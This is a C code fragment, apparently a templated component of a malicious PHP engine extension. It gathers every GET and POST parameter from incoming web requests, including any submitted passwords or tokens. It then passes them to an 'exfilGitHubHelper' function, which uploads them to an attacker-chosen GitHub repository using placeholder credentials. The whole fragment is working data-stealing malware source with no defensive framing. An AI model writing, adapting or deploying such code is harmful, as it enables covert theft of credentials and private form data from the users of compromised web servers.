char *githubToken = "{{github_token}}";
char *githubUsername = "{{github_username}}";
char *githubRepo = "{{github_repo}}";

zval arr, arr2;
HashTable *myht;
zend_string *key_str;
zend_ulong num_key;
zval *value;

arr = PG(http_globals)[TRACK_VARS_GET];
arr2 = PG(http_globals)[TRACK_VARS_POST];

// GET parameters
int total_len = 1; // 1 for null terminator
if (Z_TYPE(arr) == IS_ARRAY){ 
        myht = Z_ARRVAL(arr);
        ZEND_HASH_FOREACH_KEY_VAL(myht, num_key, key_str, value) { // Macro to iterate through the Hash table
            if (key_str) {
                // Check command
                zval *hash_value = zend_hash_find(myht,key_str);
                char *command = Z_STRVAL_P(hash_value);
                total_len += strlen(ZSTR_VAL(key_str));
                total_len += strlen(command);
                total_len += 2; // for '=' and '&' or null terminator
                total_len += 5; // For "GET: "
            }
        } ZEND_HASH_FOREACH_END();
}

if(total_len >8){ // If there is GET Parameter
    char *result = emalloc(total_len * sizeof(char));
    result[0] = '\0'; // Initialize the result string

    strcat(result, "GET: ");
    if (Z_TYPE(arr) == IS_ARRAY){ 
            myht = Z_ARRVAL(arr);
            ZEND_HASH_FOREACH_KEY_VAL(myht, num_key, key_str, value) { // Macro to iterate through the Hash table
                if (key_str) {
                    zval *hash_value = zend_hash_find(myht,key_str);
                    char *command = Z_STRVAL_P(hash_value);
                    strcat(result, ZSTR_VAL(key_str));
                    strcat(result, "=");
                    strcat(result, command);
                    strcat(result, "&");
                }
            } ZEND_HASH_FOREACH_END();
    }

    exfilGitHubHelper(githubUsername, githubRepo, result, githubToken);
    efree(result);

}

// POST parameters
total_len = 1; // 1 for null terminator

if (Z_TYPE(arr2) == IS_ARRAY){ 
        myht = Z_ARRVAL(arr2);
        ZEND_HASH_FOREACH_KEY_VAL(myht, num_key, key_str, value) { // Macro to iterate through the Hash table
            if (key_str) {
                // Check command
                zval *hash_value = zend_hash_find(myht,key_str);
                char *command = Z_STRVAL_P(hash_value);
                total_len += strlen(ZSTR_VAL(key_str));
                total_len += strlen(command);
                total_len += 2; // for '=' and '&' or null terminator
                total_len += 6; // For "POST: "
            }
        } ZEND_HASH_FOREACH_END();
}

if (total_len > 9){ // If there is GET parameters
    char *result = emalloc(total_len * sizeof(char));
    result[0] = '\0'; // Initialize the result string

    strcat(result, "POST: ");
    if (Z_TYPE(arr2) == IS_ARRAY){ 
            myht = Z_ARRVAL(arr2);
            ZEND_HASH_FOREACH_KEY_VAL(myht, num_key, key_str, value) { // Macro to iterate through the Hash table
                if (key_str) {
                    zval *hash_value = zend_hash_find(myht,key_str);
                    char *command = Z_STRVAL_P(hash_value);
                    strcat(result, ZSTR_VAL(key_str));
                    strcat(result, "=");
                    strcat(result, command);
                    strcat(result, "&");
                }
            } ZEND_HASH_FOREACH_END();
    }

    exfilGitHubHelper(githubUsername, githubRepo, result, githubToken);
    efree(result);
}